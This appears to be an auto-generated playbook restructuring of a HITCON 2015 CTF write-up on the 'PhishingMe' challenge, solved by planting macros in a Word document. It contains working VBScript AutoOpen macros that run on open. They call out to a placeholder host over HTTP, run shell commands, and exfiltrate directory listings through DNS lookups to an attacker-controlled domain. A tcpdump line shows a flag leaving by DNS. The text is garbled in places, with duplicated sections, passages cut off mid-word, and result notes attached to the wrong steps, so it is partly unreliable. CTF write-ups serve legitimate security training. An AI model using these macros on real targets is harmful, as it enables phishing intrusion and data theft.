# PhishingMe - Misc 200 Problem - Writeup by Erye Hernandez (@eryeh)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FD1CCE7B7B77F75C`
> Repository: pwning/public-writeup
> Original path: hitcon2015/misc200-phishingme/writeup.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/hitcon2015/misc200-phishingme/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Hitcon 2015
**Difficulty:** 

## Description

Given this information, the first impulse is to quickly create a malicious document using Metasploit (more info here). Metasploit automagically creates VBScript code and a reverse tcp shell payload that you just copy and paste to your Word document. This payload gives us a shell into their system so we can easily navigate and find the text file containing the flag. Despite this method working locally when we tested it, it does not solve the problem. This means that the remote system has some kind of firewall that blocks outgoing traffic. Since this is a 200 pt problem, it makes sense that solving it would require a bit more work.

## Concept

Given this information, the first impulse is to quickly create a malicious document using Metasploit (more info here). Metasploit automagically creates VBScript code and a reverse tcp shell payload that you just copy and paste to your Word document. This payload gives us a shell into their system so we can easily navigate and find the text file containing the flag. Despite this method working locally when we tested it, it does not solve the problem. This means that the remote system has some kind of firewall that blocks outgoing traffic. Since this is a 200 pt problem, it makes sense that solving it would require a bit more work.

## Objective

Reproduce the documented solution for PhishingMe - Misc 200 Problem - Writeup by Erye Hernandez (@eryeh) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- So how do we exfil all the data?
- So how do we exfil all the data? (command 2)
- Capturing the flag
- Capturing the flag (command 2)

## Tools

file, nslookup

## Phases

### exfiltration: So how do we exfil all the data?

When the reverse shell payload route failed, we decide to find alternatives to exfiltrating data. Since TCP port 80 is a common port that is not blocked, we first explore the possibility of getting data out using plain old HTTP. We use the script below to check if outgoing traffic on TCP port 80 is possible. Since we did not see any connections to our web server when we sent this script, we can safely assume that outgoing traffic on TCP port 80 is also blocked. Next, we check if DNS traffic is b

Documented artifact:
Sub AutoOpen()
  Dim objHttp: Set objHttp = CreateObject("Microsoft.XMLHTTP")

  uri = "http://X.X.X.X/poop/"
  objHttp.Open "GET", uri, False
  objHttp.send
End Sub

**Expected:** We see their server connecting to ours so this is good news! The above script also tells us that it is possible to issue command line instructions to the system via VBScript.

**Fallback:** When the reverse shell payload route failed, we decide to find alternatives to exfiltrating data.

### exfiltration: So how do we exfil all the data? (command 2)

When the reverse shell payload route failed, we decide to find alternatives to exfiltrating data. Since TCP port 80 is a common port that is not blocked, we first explore the possibility of getting data out using plain old HTTP. We use the script below to check if outgoing traffic on TCP port 80 is possible. Since we did not see any connections to our web server when we sent this script, we can safely assume that outgoing traffic on TCP port 80 is also blocked. Next, we check if DNS traffic is b

Documented artifact:
Sub AutoOpen()
  Dim objShell: Set objShell = CreateObject("WScript.Shell")
  objShell.Exec ("%comspec% /c nslookup tun.mydomain.com")
End Sub

**Expected:** We see their server connecting to ours so this is good news! The above script also tells us that it is possible to issue command line instructions to the system via VBScript.

**Fallback:** When the reverse shell payload route failed, we decide to find alternatives to exfiltrating data.

### flag_recovery: Capturing the flag

We created the VBScript below to help with the task of finding the flag in the remote system. Since we are using DNS lookup queries, we have to make sure that there are no whitespaces in the data that is sent as a DNS query so we replace whitespaces with an underscore ("_"). Although not necessary, we also replace the occurences of periods (".") with an underscore. We decide to first do a file listing of the current working directory as this would be the most logical place for the flag file to b

Documented artifact:
Sub AutoOpen()
  Dim objShell: Set objShell = CreateObject("WScript.Shell")
  Dim objFSO: Set objFSO = CreateObject("Scripting.FileSystemObject")
  Dim objFolder: Set objFolder = objFSO.GetFolder(".")
  
  objShell.Exec ("%comspec% /c nslookup " & objFolder.Path & ".tun.mydomain.com")
  
  Set colFiles = objFolder.Files
  buff = ""
  For Each objFile In colFiles
    buff = Replace(objFile.Name, " ", "_")
    buff = Replace(buff, ".", "_")
    objShell.Exec ("%comspec% /c nslookup " & buff & ".tun.mydomain.com")
  Next
End Sub

### flag_recovery: Capturing the flag (command 2)

We created the VBScript below to help with the task of finding the flag in the remote system. Since we are using DNS lookup queries, we have to make sure that there are no whitespaces in the data that is sent as a DNS query so we replace whitespaces with an underscore ("_"). Although not necessary, we also replace the occurences of periods (".") with an underscore. We decide to first do a file listing of the current working directory as this would be the most logical place for the flag file to b

Documented artifact:
17:40:10.859126 IP ec2-54-199-14-224.ap-northeast-1.compute.amazonaws.com.24390 > ns4009839.ip-192-99-5.net.domain: 22447 [1au] AAAA? <REDACTED_FLAG>.tun.mydomain.com. (93)

## Source

- Repository: `pwning/public-writeup`
- Path: `hitcon2015/misc200-phishingme/writeup.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/hitcon2015/misc200-phishingme/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
